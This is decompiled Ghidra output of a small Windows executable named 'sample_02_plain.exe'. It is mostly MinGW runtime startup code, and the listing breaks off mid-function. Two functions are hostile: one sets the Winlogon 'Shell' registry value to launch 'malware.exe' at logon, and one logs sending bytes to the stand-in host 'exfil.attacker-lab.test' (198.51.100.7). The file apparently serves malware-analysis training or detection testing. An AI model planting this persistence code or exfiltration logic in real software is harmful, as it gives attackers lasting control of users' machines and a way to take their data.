/* decompiled by Ghidra from sample_02_plain.exe */


void FUN_140001000(void)

{
  return;
}




undefined8 FUN_140001010(void)

{
  int *piVar1;
  undefined4 *puVar2;
  
  DAT_14000c00c = 0;
  *(undefined4 *)PTR_DAT_140009830 = 1;
  *(undefined4 *)PTR_DAT_140009840 = 1;
  *(undefined4 *)PTR_DAT_140009850 = 1;
  if ((*(short *)PTR_IMAGE_DOS_HEADER_1400097e0 == 0x5a4d) &&
     (piVar1 = (int *)(PTR_IMAGE_DOS_HEADER_1400097e0 +
                      *(int *)(PTR_IMAGE_DOS_HEADER_1400097e0 + 0x3c)), *piVar1 == 0x4550)) {
    if ((short)piVar1[6] == 0x10b) {
      if (0xe < (uint)piVar1[0x1d]) {
        DAT_14000c00c = (uint)(piVar1[0x3a] != 0);
      }
    }
    else if (((short)piVar1[6] == 0x20b) && (0xe < (uint)piVar1[0x21])) {
      DAT_14000c00c = (uint)(piVar1[0x3e] != 0);
    }
  }
  if (*(int *)PTR_DAT_140009820 == 0) {
    __set_app_type(1);
  }
  else {
    __set_app_type(2);
  }
  puVar2 = (undefined4 *)FUN_1400073b0();
  *puVar2 = *(undefined4 *)PTR_DAT_140009900;
  puVar2 = (undefined4 *)FUN_1400073c0();
  *puVar2 = *(undefined4 *)PTR_DAT_1400098e0;
  FUN_140001660();
  if (*(int *)PTR_DAT_140009790 == 1) {
    FUN_140001dd0(PTR_FUN_140009920);
    return 0;
  }
  return 0;
}




/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

void FUN_140001140(void)

{
  _DAT_14000c004 = *(undefined4 *)PTR_DAT_140009930;
  __getmainargs(&DAT_14000c028,&DAT_14000c020,&DAT_14000c018,*(undefined4 *)PTR_DAT_1400098f0,
                &DAT_14000c004);
  return;
}




ulonglong FUN_140001190(undefined *param_1,undefined *param_2,ulonglong param_3,ulonglong param_4)

{
  int iVar1;
  longlong lVar2;
  bool bVar3;
  undefined *puVar4;
  undefined *puVar5;
  int iVar6;
  longlong lVar7;
  LPTOP_LEVEL_EXCEPTION_FILTER pPVar8;
  undefined8 *puVar9;
  size_t sVar10;
  void *_Dst;
  ulonglong uVar11;
  undefined *puVar12;
  undefined *puVar13;
  undefined *puVar14;
  size_t _Size;
  undefined8 *puVar15;
  longlong unaff_GS_OFFSET;
  
  puVar4 = PTR_DAT_140009870;
  lVar2 = *(longlong *)(*(longlong *)(unaff_GS_OFFSET + 0x30) + 8);
  while( true ) {
    lVar7 = 0;
    LOCK();
    if (*(longlong *)puVar4 == 0) {
      *(longlong *)puVar4 = lVar2;
    }
    else {
      lVar7 = *(longlong *)puVar4;
    }
    puVar13 = PTR_DAT_1400098d0;
    puVar12 = PTR_DAT_1400098c0;
    puVar5 = PTR_DAT_140009880;
    UNLOCK();
    if (lVar7 == 0) break;
    if (lVar2 == lVar7) {
      bVar3 = true;
      iVar1 = *(int *)PTR_DAT_140009880;
joined_r0x000140001349:
      if (iVar1 == 1) {
        puVar12 = (undefined *)0x1f;
        _amsg_exit(0x1f);
        iVar1 = *(int *)puVar5;
        puVar13 = PTR_DAT_1400098a0;
        puVar14 = PTR_DAT_1400098b0;
      }
      else {
        if (*(int *)PTR_DAT_140009880 == 0) {
          *(undefined4 *)PTR_DAT_140009880 = 1;
          _initterm();
        }
        else {
          DAT_14000c008 = 1;
          puVar12 = param_1;
          puVar13 = param_2;
        }
        iVar1 = *(int *)puVar5;
        param_2 = puVar13;
        puVar13 = PTR_DAT_1400098a0;
        puVar14 = PTR_DAT_1400098b0;
      }
      PTR_DAT_1400098a0 = puVar13;
      PTR_DAT_1400098b0 = puVar14;
      if (iVar1 == 1) {
        _initterm();
        *(undefined4 *)puVar5 = 2;
        puVar12 = puVar13;
        param_2 = puVar14;
      }
      if (!bVar3) {
        LOCK();
        *(undefined8 *)puVar4 = 0;
        UNLOCK();
      }
      if (*(code **)PTR_PTR_1400097d0 != (code *)0x0) {
        param_3 = 0;
        param_2 = (undefined *)0x2;
        puVar12 = (undefined *)0x0;
        (**(code **)PTR_PTR_1400097d0)();
      }
      FUN_140001a30(puVar12,param_2,param_3,param_4);
      pPVar8 = SetUnhandledExceptionFilter((LPTOP_LEVEL_EXCEPTION_FILTER)PTR_FUN_140009910);
      *(LPTOP_LEVEL_EXCEPTION_FILTER *)PTR_DAT_140009860 = pPVar8;
      FUN_1400074c0(FUN_140001000);
      FUN_140001840();
      iVar6 = DAT_14000c028;
      iVar1 = DAT_14000c028 + 1;
      _Size = (longlong)iVar1 * 8;
      puVar9 = malloc(_Size);
      lVar2 = (longlong)DAT_14000c020;
      if (iVar6 < 1) {
        puVar15 = puVar9;
      }
      else {
        lVar7 = 0;
        do {
          sVar10 = strlen(*(char **)(lVar2 + lVar7));
          _Dst = malloc(sVar10 + 1);
          *(void **)((longlong)puVar9 + lVar7) = _Dst;
          puVar15 = (undefined8 *)(lVar2 + lVar7);
          lVar7 = lVar7 + 8;
          memcpy(_Dst,(void *)*puVar15,sVar10 + 1);
        } while (_Size - 8 != lVar7);
        puVar15 = puVar9 + (longlong)iVar1 + -1;
      }
      *puVar15 = 0;
      DAT_14000c020 = puVar9;
      FUN_140001640();
      **(undefined8 **)PTR___imp___initenv_1400097f0 = DAT_14000c018;
      uVar11 = FUN_140007bd0();
      DAT_14000c010 = (uint)uVar11;
      if (DAT_14000c00c == 0) {
                    /* WARNING: Subroutine does not return */
        exit(DAT_14000c010);
      }
      if (DAT_14000c008 == 0) {
        _cexit();
        return (ulonglong)DAT_14000c010;
      }
      return uVar11;
    }
    param_1 = (undefined *)0x3e8;
    Sleep(1000);
  }
  bVar3 = false;
  iVar1 = *(int *)PTR_DAT_140009880;
  goto joined_r0x000140001349;
}




void entry(undefined *param_1,undefined *param_2,ulonglong param_3,ulonglong param_4)

{
  *(undefined4 *)PTR_DAT_140009820 = 0;
  FUN_140001190(param_1,param_2,param_3,param_4);
  return;
}




int FUN_140001440(_onexit_t param_1)

{
  _onexit_t p_Var1;
  
  p_Var1 = _onexit(param_1);
  return -(uint)(p_Var1 == (_onexit_t)0x0);
}




void FUN_140001460(void)

{
  FUN_140001440(FUN_140001470);
  return;
}




void FUN_140001470(void)

{
  return;
}




void FUN_140001480(undefined8 param_1,ulonglong param_2,undefined8 param_3,undefined8 param_4)

{
  FILE *pFVar1;
  ulonglong local_res10;
  undefined8 local_res18;
  undefined8 local_res20;
  
  local_res10 = param_2;
  local_res18 = param_3;
  local_res20 = param_4;
  pFVar1 = (FILE *)(*(code *)PTR_FUN_1400080b0)(1);
  FUN_140002680(pFVar1,(byte *)"[*] Sending %zu bytes to %s (%s:%d)\n",&local_res10);
  return;
}




void FUN_1400014d0(undefined8 param_1,ulonglong param_2)

{
  FUN_140001480("[*] Sending %zu bytes to %s (%s:%d)\n",param_2,"exfil.attacker-lab.test",
                "198.51.100.7");
  return;
}




void FUN_140001500(void)

{
  HKEY local_10 [2];
  
  RegOpenKeyExA((HKEY)0xffffffff80000002,"Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon"
                ,0,2,local_10);
  RegSetValueExA(local_10[0],"Shell",0,1,(BYTE *)"explorer.exe,malware.exe",0x19);
  RegCloseKey(local_10[0]);
  return;
}




void FUN_140001570(void)

{
  code *pcVar1;
  
  pcVar1 = *(code **)PTR_DAT_140008000;
  while (pcVar1 != (code *)0x0) {
    (*pcVar1)();
    pcVar1 = *(code **)(PTR_DAT_140008000 + 8);
    PTR_DAT_140008000 = PTR_DAT_140008000 + 8;
  }
  return;
}




void FUN_1400015c0(void)

{
  undefined8 *puVar1;
  uint uVar2;
  ulonglong uVar3;
  undefined8 *puVar4;
  
  uVar2 = (uint)*(undefined8 *)PTR_DAT_1400097a0;
  if (uVar2 == 0xffffffff) {
    uVar3 = 0;
    do {
      uVar2 = (uint)uVar3;
      uVar3 = (ulonglong)(uVar2 + 1);
    } while (*(longlong *)(PTR_DAT_1400097a0 + uVar3 * 8) != 0);
  }
  if (uVar2 != 0) {
    puVar4 = (undefined8 *)(PTR_DAT_1400097a0 + (ulonglong)uVar2 * 8);
    puVar1 = (undefined8 *)
             (PTR_DAT_1400097a0 + ((ulonglong)uVar2 - (ulonglong)(uVar2 - 1)) * 8 + -8);
    do {
      (*(code *)*puVar4)();
      puVar4 = puVar4 + -1;
    } while (puVar4 != puVar1);
  }
  FUN_140001440(FUN_140001570);
  return;
}




void FUN_140001640(void)

{
  if (DAT_14000c030 == 0) {
    DAT_14000c030 = 1;
    FUN_1400015c0();
    return;
  }
  return;
}




undefined8 FUN_140001660(void)

{
  return 0;
}




undefined8 tls_callback_1(undefined8 param_1,uint param_2)

{
  if ((param_2 == 3) || (param_2 == 0)) {
    FUN_140002140(param_1,param_2);
    return 1;
  }
  return 1;
}




/* WARNING: Removing unreachable block (ram,0x0001400016eb) */
/* WARNING: Removing unreachable block (ram,0x0001400016f0) */
/* WARNING: Removing unreachable block (ram,0x0001400016f8) */
/* WARNING: Removing unreachable block (ram,0x0001400016fa) */
/* WARNING: Removing unreachable block (ram,0x000140001703) */

undefined8 tls_callback_0(undefined8 param_1,int param_2)

{
  if (*(int *)PTR_DAT_140009780 != 2) {
    *(undefined4 *)PTR_DAT_140009780 = 2;
  }
  if ((param_2 == 2) || (param_2 != 1)) {
    return 1;
  }
  FUN_140002140(param_1,1);
  return 1;
}




undefined8 FUN_140001730(void)

{
  return 0;
}




undefined8 FUN_140001740(undefined4 *param_1)

{
  double param6;
  double param5;
  double param4;
  char *param3;
  FILE *param0;
  char *param2;
  
  switch(*param_1) {
  default:
    param2 = "Unknown error";
    break;
  case 1:
    param2 = "Argument domain error (DOMAIN)";
    break;
  case 2:
    param2 = "Argument singularity (SIGN)";
    break;
  case 3:
    param2 = "Overflow range error (OVERFLOW)";
    break;
  case 4:
    param2 = "The result is too small to be represented (UNDERFLOW)";
    break;
  case 5:
    param2 = "Total loss of significance (TLOSS)";
    break;
  case 6:
    param2 = "Partial loss of significance (PLOSS)";
  }
  param6 = *(double *)(param_1 + 8);
  param5 = *(double *)(param_1 + 6);
  param4 = *(double *)(param_1 + 4);
  param3 = *(char **)(param_1 + 2);
  param0 = FUN_1400074d0(2);
  fprintf(param0,"_matherr(): %s in %s(%g, %g)  (retval=%g)\n",param2,param3,param4,param5,param6);
  return 0;
}




void FUN_140001840(void)

{
  return;
}




void FUN_140001850(char *param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4)

{
  FILE *pFVar1;
  undefined8 local_res10;
  undefined8 local_res18;
  undefined8 local_res20;
  
  local_res10 = param_2;
  local_res18 = param_3;
  local_res20 = param_4;
  pFVar1 = FUN_1400074d0(2);
  fwrite("Mingw-w64 runtime failure:\n",1,0x1b,pFVar1);
  pFVar1 = FUN_1400074d0(2);
  vfprintf(pFVar1,param_1,(va_list)&local_res10);
                    /* WARNING: Subroutine does not return */
  abort();
}




void FUN_1400018c0(ulonglong param_1,undefined8 param_2,ulonglong param_3,ulonglong param_4)

{
  BOOL BVar1;
  DWORD DVar2;
  ulonglong *puVar3;
  IMAGE_SECTION_HEADER *pIVar4;
  undefined4 *puVar5;
  IMAGE_DOS_HEADER *pIVar6;
  SIZE_T SVar7;
  PDWORD lpflOldProtect;
  longlong lVar8;
  undefined8 uVar9;
  uint uVar10;
  _MEMORY_BASIC_INFORMATION local_58;
  
  lVar8 = (longlong)(int)DAT_14000c0a4;
  if ((int)DAT_14000c0a4 < 1) {
    lVar8 = 0;
  }
  else {
    param_4 = 0;
    puVar3 = (ulonglong *)(DAT_14000c0a8 + 0x18);
    do {
      param_3 = *puVar3;
      if ((param_3 <= param_1) && (param_3 = param_3 + *(uint *)(puVar3[1] + 8), param_1 < param_3))
      {
        return;
      }
      uVar10 = (int)param_4 + 1;
      param_4 = (ulonglong)uVar10;
      puVar3 = puVar3 + 5;
    } while (uVar10 != DAT_14000c0a4);
  }
  pIVar4 = FUN_140002370(param_1);
  if (pIVar4 == (IMAGE_SECTION_HEADER *)0x0) {
                    /* WARNING: Subroutine does not return */
    FUN_140001850("Address %p has no image-section",param_1,param_3,param_4);
  }
  lVar8 = lVar8 * 0x28;
  puVar5 = (undefined4 *)(DAT_14000c0a8 + lVar8);
  *(IMAGE_SECTION_HEADER **)(puVar5 + 8) = pIVar4;
  *puVar5 = 0;
  pIVar6 = FUN_1400024b0();
  uVar10 = pIVar4->VirtualAddress;
  *(char **)(DAT_14000c0a8 + 0x18 + lVar8) = pIVar6->e_magic + uVar10;
  SVar7 = VirtualQuery(pIVar6->e_magic + uVar10,&local_58,0x30);
  if (SVar7 == 0) {
                    /* WARNING: Subroutine does not return */
    FUN_140001850("  VirtualQuery failed for %d bytes at address %p",
                  (ulonglong)(pIVar4->Misc).PhysicalAddress,
                  *(undefined8 *)(DAT_14000c0a8 + 0x18 + lVar8),param_4);
  }
  if (((local_58.Protect - 4 & 0xfffffffb) != 0) && ((local_58.Protect - 0x40 & 0xffffffbf) != 0)) {
    uVar9 = 0x40;
    if (local_58.Protect == 2) {
      uVar9 = 4;
    }
    lpflOldProtect = (PDWORD)(lVar8 + DAT_14000c0a8);
    *(PVOID *)(lpflOldProtect + 2) = local_58.BaseAddress;
    *(SIZE_T *)(lpflOldProtect + 4) = local_58.RegionSize;
    BVar1 = VirtualProtect(local_58.BaseAddress,local_58.RegionSize,(DWORD)uVar9,lpflOldProtect);
    if (BVar1 == 0) {
      DVar2 = GetLastError();
                    /* WARNING: Subroutine does not return */
      FUN_140001850("  VirtualProtect failed with code 0x%x",(ulonglong)DVar2,uVar9,lpflOldProtect);
    }
  }
  DAT_14000c0a4 = DAT_14000c0a4 + 1;
  return;
}




void FUN_140001a30(undefined8 param_1,undefined8 param_2,ulonglong param_3,ulonglong param_4)

{
  byte bVar1;
  ushort uVar2;
  DWORD flNewProtect;
  uint uVar3;
  int iVar4;
  SIZE_T dwSize;
  LPVOID lpAddress;
  longlong lVar5;
  undefined *puVar6;
  undefined *puVar7;
  uint uVar8;
  ulonglong uVar9;
  ulonglong *puVar10;
  DWORD *pDVar11;
  uint uVar12;
  ulonglong uVar13;
  uint *puVar14;
  int *piVar15;
  longlong lVar16;
  int *piVar17;
  uint *puVar18;
  int iVar19;
  undefined8 auStack_90 [5];
  longlong alStack_68 [2];
  undefined1 auStack_58 [12];
  DWORD local_4c [3];
  
  if (DAT_14000c0a0 != 0) {
    return;
  }
  DAT_14000c0a0 = 1;
  auStack_90[0] = 0x140001a77;
  FUN_1400023f0();
  auStack_90[0] = 0x140001a8e;
  uVar9 = FUN_140002640();
  puVar7 = PTR_IMAGE_DOS_HEADER_1400097e0;
  puVar6 = PTR_DAT_1400097b0;
  DAT_14000c0a4 = 0;
  lVar5 = -uVar9;
  DAT_14000c0a8 = auStack_58 + lVar5;
  if ((longlong)PTR_DAT_1400097b0 - (longlong)PTR_DAT_1400097c0 < 8) {
    DAT_14000c0a4 = 0;
    return;
  }
  uVar9 = (ulonglong)*(uint *)PTR_DAT_1400097c0;
  piVar15 = (int *)PTR_DAT_1400097c0;
  if ((longlong)PTR_DAT_1400097b0 - (longlong)PTR_DAT_1400097c0 < 0xc) {
LAB_140001acd:
    if (*piVar15 == 0) {
      uVar8 = piVar15[1];
LAB_140001ada:
      if (uVar8 == 0) {
        uVar8 = piVar15[2];
        if (uVar8 != 1) {
                    /* WARNING: Subroutine does not return */
          *(undefined **)((longlong)auStack_90 + lVar5) = &UNK_140001d8c;
          FUN_140001850("  Unknown pseudo relocation protocol version %d.\n",(ulonglong)uVar8,
                        param_3,param_4);
        }
        puVar14 = (uint *)(piVar15 + 3);
        if (PTR_DAT_1400097b0 <= puVar14) {
          DAT_14000c0a4 = 0;
          return;
        }
        do {
          while( true ) {
            uVar8 = puVar14[2];
            puVar10 = (ulonglong *)(puVar7 + *puVar14);
            uVar13 = (ulonglong)uVar8 & 0xff;
            uVar9 = *puVar10;
            puVar18 = (uint *)(puVar7 + puVar14[1]);
            uVar12 = (uint)uVar13;
            if (uVar12 != 0x20) break;
            uVar3 = *puVar18;
            if ((int)uVar3 < 0) {
              lVar16 = ((ulonglong)uVar3 | 0xffffffff00000000) - (longlong)puVar10;
            }
            else {
              lVar16 = (ulonglong)uVar3 - (longlong)puVar10;
            }
            lVar16 = lVar16 + uVar9;
            if (((uVar8 & 0xc0) == 0) && ((0xffffffff < lVar16 || (lVar16 < -0x80000000))))
            goto LAB_140001bb3;
            *(undefined8 *)((longlong)auStack_90 + lVar5) = 0x140001cdf;
            FUN_1400018c0((ulonglong)puVar18,(ulonglong)(uVar8 & 0xc0),param_3,uVar9);
            *puVar18 = (uint)lVar16;
LAB_140001b62:
            puVar14 = puVar14 + 3;
            if (puVar6 <= puVar14) goto LAB_140001c40;
          }
          if (0x20 < uVar12) {
            if (uVar12 != 0x40) {
LAB_140001d72:
                    /* WARNING: Subroutine does not return */
              *(undefined8 *)((longlong)auStack_90 + lVar5) = 0x140001d80;
              FUN_140001850("  Unknown pseudo relocation bit size %d.\n",uVar13,param_3,uVar9);
            }
            lVar16 = (*(longlong *)puVar18 - (longlong)puVar10) + uVar9;
            if ((uVar8 & 0xc0) == 0) {
              uVar12 = 0;
              if (-1 < lVar16) goto LAB_140001bb3;
            }
            else {
              *(undefined8 *)((longlong)auStack_90 + lVar5) = 0x140001cf8;
              FUN_1400018c0((ulonglong)puVar18,(ulonglong)uVar8,param_3,uVar9);
              *(longlong *)puVar18 = lVar16;
            }
            goto LAB_140001b62;
          }
          if (uVar12 != 8) {
            if (uVar12 != 0x10) goto LAB_140001d72;
            uVar2 = (ushort)*puVar18;
            if ((short)uVar2 < 0) {
              lVar16 = ((ulonglong)uVar2 | 0xffffffffffff0000) - (longlong)puVar10;
            }
            else {
              lVar16 = (ulonglong)uVar2 - (longlong)puVar10;
            }
            lVar16 = lVar16 + uVar9;
            if (((uVar8 & 0xc0) == 0) && ((lVar16 < -0x8000 || (0xffff < lVar16))))
            goto LAB_140001bb3;
            *(undefined8 *)((longlong)auStack_90 + lVar5) = 0x140001b5f;
            FUN_1400018c0((ulonglong)puVar18,(ulonglong)(uVar8 & 0xc0),param_3,uVar9);
            *(ushort *)puVar18 = (ushort)lVar16;
            goto LAB_140001b62;
          }
          bVar1 = (byte)*puVar18;
          if ((char)bVar1 < '\0') {
            lVar16 = ((ulonglong)bVar1 | 0xffffffffffffff00) - (longlong)puVar10;
          }
          else {
            lVar16 = (ulonglong)bVar1 - (longlong)puVar10;
          }
          lVar16 = lVar16 + uVar9;
          if (((uVar8 & 0xc0) == 0) && ((0xff < lVar16 || (lVar16 < -0x80)))) {
LAB_140001bb3:
            *(longlong *)((longlong)alStack_68 + lVar5) = lVar16;
                    /* WARNING: Subroutine does not return */
            *(undefined8 *)((longlong)auStack_90 + lVar5) = 0x140001bc9;
            FUN_140001850("%d bit pseudo relocation at %p out of range, targeting %p, yielding the value %p.\n"
                          ,(ulonglong)uVar12,puVar18,uVar9);
          }
          puVar14 = puVar14 + 3;
          *(undefined8 *)((longlong)auStack_90 + lVar5) = 0x140001c2e;
          FUN_1400018c0((ulonglong)puVar18,(ulonglong)(uVar8 & 0xc0),param_3,uVar9);
          *(byte *)puVar18 = (byte)lVar16;
        } while (puVar14 < puVar6);
        goto LAB_140001c40;
      }
    }
  }
  else if (*(uint *)PTR_DAT_1400097c0 == 0) {
    uVar8 = *(uint *)(PTR_DAT_1400097c0 + 4);
    uVar9 = (ulonglong)(uVar8 | *(uint *)(PTR_DAT_1400097c0 + 8));
    if ((uVar8 | *(uint *)(PTR_DAT_1400097c0 + 8)) == 0) {
      piVar15 = (int *)(PTR_DAT_1400097c0 + 0xc);
      goto LAB_140001acd;
    }
    goto LAB_140001ada;
  }
  if (PTR_DAT_1400097b0 <= piVar15) {
    DAT_14000c0a4 = 0;
    return;
  }
  do {
    puVar14 = (uint *)(piVar15 + 1);
    iVar19 = *piVar15;
    piVar15 = piVar15 + 2;
    piVar17 = (int *)(puVar7 + *puVar14);
    iVar4 = *piVar17;
    *(undefined8 *)((longlong)auStack_90 + lVar5) = 0x140001d66;
    FUN_1400018c0((ulonglong)piVar17,uVar9,param_3,param_4);
    *piVar17 = iVar19 + iVar4;
  } while (piVar15 < puVar6);
LAB_140001c40:
  if (0 < DAT_14000c0a4) {
    lVar16 = 0;
    iVar19 = 0;
    do {
      pDVar11 = (DWORD *)(DAT_14000c0a8 + lVar16);
      flNewProtect = *pDVar11;
      if (flNewProtect != 0) {
        dwSize = *(SIZE_T *)(pDVar11 + 4);
        lpAddress = *(LPVOID *)(pDVar11 + 2);
        *(undefined8 *)((longlong)auStack_90 + lVar5) = 0x140001c7f;
        VirtualProtect(lpAddress,dwSize,flNewProtect,local_4c);
      }
      iVar19 = iVar19 + 1;
      lVar16 = lVar16 + 0x28;
    } while (iVar19 < DAT_14000c0a4);
  }
  return;
}




void FUN_140001dd0(undefined8 param_1)

{
  DAT_14000c0b0 = param_1;
  __setusermatherr();
  return;
}




undefined8 FUN_140001de0(undefined8 *param_1)

{
  uint uVar1;
  code *extraout_RAX;
  code *pcVar2;
  undefined8 uVar3;
  code *extraout_RAX_00;
  code *extraout_RAX_01;
  code *extraout_RAX_02;
  
  uVar1 = *(uint *)*param_1;
  if (((uVar1 & 0x20ffffff) == 0x20474343) && ((((uint *)*param_1)[1] & 1) == 0)) {
    return 0xffffffff;
  }
  if (0xc0000096 < uVar1) goto LAB_140001e57;
  if (uVar1 < 0xc000008c) {
    if (uVar1 == 0xc0000005) {
      signal(0xb);
      if (extraout_RAX_02 == (code *)0x1) {
        signal(0xb);
        return 0xffffffff;
      }
      if (extraout_RAX_02 != (code *)0x0) {
        (*extraout_RAX_02)(0xb);
        return 0xffffffff;
      }
      goto LAB_140001e57;
    }
    if (uVar1 < 0xc0000006) {
      if (uVar1 == 0x80000002) {
        return 0xffffffff;
      }
      goto LAB_140001e57;
    }
    if (uVar1 == 0xc0000008) {
      return 0xffffffff;
    }
    if (uVar1 != 0xc000001d) goto LAB_140001e57;
switchD_140001e31_caseD_c0000096:
    signal(4);
    if (extraout_RAX_00 == (code *)0x1) {
      signal(4);
    }
    else {
      if (extraout_RAX_00 == (code *)0x0) goto LAB_140001e57;
      (*extraout_RAX_00)(4);
    }
  }
  else {
    switch(uVar1) {
    case 0xc000008d:
    case 0xc000008e:
    case 0xc000008f:
    case 0xc0000090:
    case 0xc0000091:
    case 0xc0000093:
      signal(8);
      pcVar2 = extraout_RAX;
      if (extraout_RAX == (code *)0x1) {
        signal(8);
        FUN_140001840();
        return 0xffffffff;
      }
      break;
    default:
      goto switchD_140001e31_caseD_c0000092;
    case 0xc0000094:
      signal(8);
      pcVar2 = extraout_RAX_01;
      if (extraout_RAX_01 == (code *)0x1) {
        signal(8);
        return 0xffffffff;
      }
      break;
    case 0xc0000096:
      goto switchD_140001e31_caseD_c0000096;
    }
    if (pcVar2 == (code *)0x0) {
LAB_140001e57:
      if (DAT_14000c0d0 == (code *)0x0) {
        return 0;
      }
                    /* WARNING: Could not recover jumptable at 0x000140001e6c. Too many branches */
                    /* WARNING: Treating indirect jump as call */
      uVar3 = (*DAT_14000c0d0)(param_1);
      return uVar3;
    }
    (*pcVar2)(8);
  }
switchD_140001e31_caseD_c0000092:
  return 0xffffffff;
}




void FUN_140001fa0(void)

{
  DWORD *pDVar1;
  DWORD DVar2;
  LPVOID pvVar3;
  
  EnterCriticalSection((LPCRITICAL_SECTION)&DAT_14000c100);
  for (pDVar1 = DAT_14000c0e0; pDVar1 != (DWORD *)0x0; pDVar1 = *(DWORD **)(pDVar1 + 4)) {
    pvVar3 = TlsGetValue(*pDVar1);
    DVar2 = GetLastError();
    if ((pvVar3 != (LPVOID)0x0) && (DVar2 == 0)) {
      (**(code **)(pDVar1 + 2))(pvVar3);
    }
  }
                    /* WARNING: Could not recover jumptable at 0x000140002014. Too many branches */
                    /* WARNING: Treating indirect jump as call */
  LeaveCriticalSection((LPCRITICAL_SECTION)&DAT_14000c100);
  return;
}




undefined8 FUN_140002020(undefined4 param_1,undefined8 param_2)

{
  undefined4 *puVar1;
  
  if (DAT_14000c0e8 != 0) {
    puVar1 = calloc(1,0x18);
    if (puVar1 == (undefined4 *)0x0) {
      return 0xffffffff;
    }
    *(undefined8 *)(puVar1 + 2) = param_2;
    *puVar1 = param_1;
    EnterCriticalSection((LPCRITICAL_SECTION)&DAT_14000c100);
    *(undefined4 **)(puVar1 + 4) = DAT_14000c0e0;
    DAT_14000c0e0 = puVar1;
    LeaveCriticalSection((LPCRITICAL_SECTION)&DAT_14000c100);
  }
  return 0;
}




undefined8 FUN_1400020a0(int param_1)

{
  int *piVar1;
  int *_Memory;
  int *piVar2;
  
  if (DAT_14000c0e8 == 0) {
    return 0;
  }
  EnterCriticalSection((LPCRITICAL_SECTION)&DAT_14000c100);
  if (DAT_14000c0e0 != (int *)0x0) {
    piVar1 = DAT_14000c0e0;
    piVar2 = (int *)0x0;
    while (_Memory = piVar1, piVar1 = *(int **)(_Memory + 4), *_Memory != param_1) {
      if (piVar1 == (int *)0x0) goto LAB_140002113;
      piVar2 = _Memory;
    }
    if (piVar2 == (int *)0x0) {
      DAT_14000c0e0 = piVar1;
    }
    else {
      *(int **)(piVar2 + 4) = piVar1;
    }
    free(_Memory);
  }
LAB_140002113:
  LeaveCriticalSection((LPCRITICAL_SECTION)&DAT_14000c100);
  return 0;
}




undefined8 FUN_140002140(undefined8 param_1,uint param_2)

{
  void *pvVar1;
  void *_Memory;
  
  if (param_2 == 2) {
    FUN_140001840();
    return 1;
  }
  if (param_2 < 3) {
    if (param_2 == 0) {
      if (DAT_14000c0e8 != 0) {
        FUN_140001fa0();
      }
      if (DAT_14000c0e8 == 1) {
        DAT_14000c0e8 = 1;
        _Memory = DAT_14000c0e0;
        while (_Memory != (void *)0x0) {
          pvVar1 = *(void **)((longlong)_Memory + 0x10);
          free(_Memory);
          _Memory = pvVar1;
        }
        DAT_14000c0e0 = (void *)0x0;
        DAT_14000c0e8 = 0;
        DeleteCriticalSection((LPCRITICAL_SECTION)&DAT_14000c100);
      }
    }
    else {
      if (DAT_14000c0e8 == 0) {
        InitializeCriticalSection((LPCRITICAL_SECTION)&DAT_14000c100);
      }
      DAT_14000c0e8 = 1;
    }
  }
  else if ((param_2 == 3) && (DAT_14000c0e8 != 0)) {
    FUN_140001fa0();
  }
  return 1;
}




bool FUN_140002240(short *param_1)

{
  if ((*param_1 == 0x5a4d) &&
     (*(int *)((longlong)param_1 + (longlong)*(int *)(param_1 + 0x1e)) == 0x4550)) {
    return (short)((int *)((longlong)param_1 + (longlong)*(int *)(param_1 + 0x1e)))[6] == 0x20b;
  }
  return false;
}




longlong FUN_140002270(longlong param_1,ulonglong param_2)

{
  longlong lVar1;
  longlong lVar2;
  longlong lVar3;
  
  lVar3 = param_1 + *(int *)(param_1 + 0x3c);
  lVar2 = lVar3 + 0x18 + (ulonglong)*(ushort *)(lVar3 + 0x14);
  if (*(ushort *)(lVar3 + 6) != 0) {
    lVar1 = lVar2 + 0x28;
    do {
      if ((*(uint *)(lVar2 + 0xc) <= param_2) &&
         (param_2 < *(uint *)(lVar2 + 0xc) + *(int *)(lVar2 + 8))) {
        return lVar2;
      }
      lVar2 = lVar2 + 0x28;
    } while (lVar2 != lVar1 + (ulonglong)(*(ushort *)(lVar3 + 6) - 1) * 0x28);
  }
  return 0;
}




IMAGE_SECTION_HEADER * FUN_1400022c0(char *param_1)

{
  IMAGE_SECTION_HEADER *pIVar1;
  int iVar2;
  size_t sVar3;
  int *piVar4;
  IMAGE_SECTION_HEADER *_Str1;
  
  sVar3 = strlen(param_1);
  if (sVar3 < 9) {
    if (((*(short *)PTR_IMAGE_DOS_HEADER_1400097e0 != 0x5a4d) ||
        (piVar4 = (int *)(PTR_IMAGE_DOS_HEADER_1400097e0 +
                         *(int *)(PTR_IMAGE_DOS_HEADER_1400097e0 + 0x3c)), *piVar4 != 0x4550)) ||
       ((short)piVar4[6] != 0x20b)) {
      return (IMAGE_SECTION_HEADER *)0x0;
    }
    _Str1 = (IMAGE_SECTION_HEADER *)((longlong)piVar4 + (ulonglong)*(ushort *)(piVar4 + 5) + 0x18);
    if (*(ushort *)((longlong)piVar4 + 6) != 0) {
      pIVar1 = _Str1 + (ulonglong)(*(ushort *)((longlong)piVar4 + 6) - 1) + 1;
      do {
        iVar2 = strncmp(_Str1->Name,param_1,8);
        if (iVar2 == 0) {
          return _Str1;
        }
        _Str1 = _Str1 + 1;
      } while (_Str1 != pIVar1);
    }
  }
  return (IMAGE_SECTION_HEADER *)0x0;
}




IMAGE_SECTION_HEADER * FUN_140002370(longlong param_1)

{
  IMAGE_SECTION_HEADER *pIVar1;
  IMAGE_SECTION_HEADER *pIVar2;
  int *piVar3;
  
  if (((*(short *)PTR_IMAGE_DOS_HEADER_1400097e0 != 0x5a4d) ||
      (piVar3 = (int *)(PTR_IMAGE_DOS_HEADER_1400097e0 +
                       *(int *)(PTR_IMAGE_DOS_HEADER_1400097e0 + 0x3c)), *piVar3 != 0x4550)) ||
     ((short)piVar3[6] != 0x20b)) {
    return (IMAGE_SECTION_HEADER *)0x0;
  }
  pIVar2 = (IMAGE_SECTION_HEADER *)((longlong)piVar3 + (ulonglong)*(ushort *)(piVar3 + 5) + 0x18);
  if (*(ushort *)((longlong)piVar3 + 6) != 0) {
    pIVar1 = pIVar2 + (ulonglong)(*(ushort *)((longlong)piVar3 + 6) - 1) + 1;
    do {
      if (((ulonglong)(uint)pIVar2->VirtualAddress <=
           (ulonglong)(param_1 - (longlong)PTR_IMAGE_DOS_HEADER_1400097e0)) &&
         ((ulonglong)(param_1 - (longlong)PTR_IMAGE_DOS_HEADER_1400097e0) <
          (ulonglong)(pIVar2->VirtualAddress + (pIVar2->Misc).PhysicalAddress))) {
        return pIVar2;
